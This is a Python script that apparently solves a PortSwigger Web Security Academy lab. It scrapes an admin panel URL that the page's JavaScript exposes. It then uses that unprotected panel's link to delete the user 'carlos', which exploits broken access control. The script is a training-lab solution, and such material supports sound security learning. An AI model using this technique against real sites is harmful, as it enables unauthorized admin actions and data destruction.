import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

base_url = input("Enter lab URL: ")
# base_url = "https://0af8002b039b14e6803dad4700fe0075.web-security-academy.net"

session = requests.Session()

response = session.get(base_url)
print("=" * 60)
print("Getting JS snippet from source code")
print("=" * 60)
soup = BeautifulSoup(response.text, "html.parser")
scripts = soup.find_all(
    "script",
    string=lambda text: text and "isAdmin" in text
)
text = scripts[0].get_text()
print(text)
print("=" * 60)
print("Getting sensitive URL from JS snippet: ")
admin_url = text.split("setAttribute('href', '")[1].split("'")[0]
print(admin_url)

response = session.get(urljoin(base_url, admin_url))
# print(response.text)

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)
print("=" * 60)
print("Getting carlos delete link: ")

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("User deleted successfully")
else:
    print("User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)
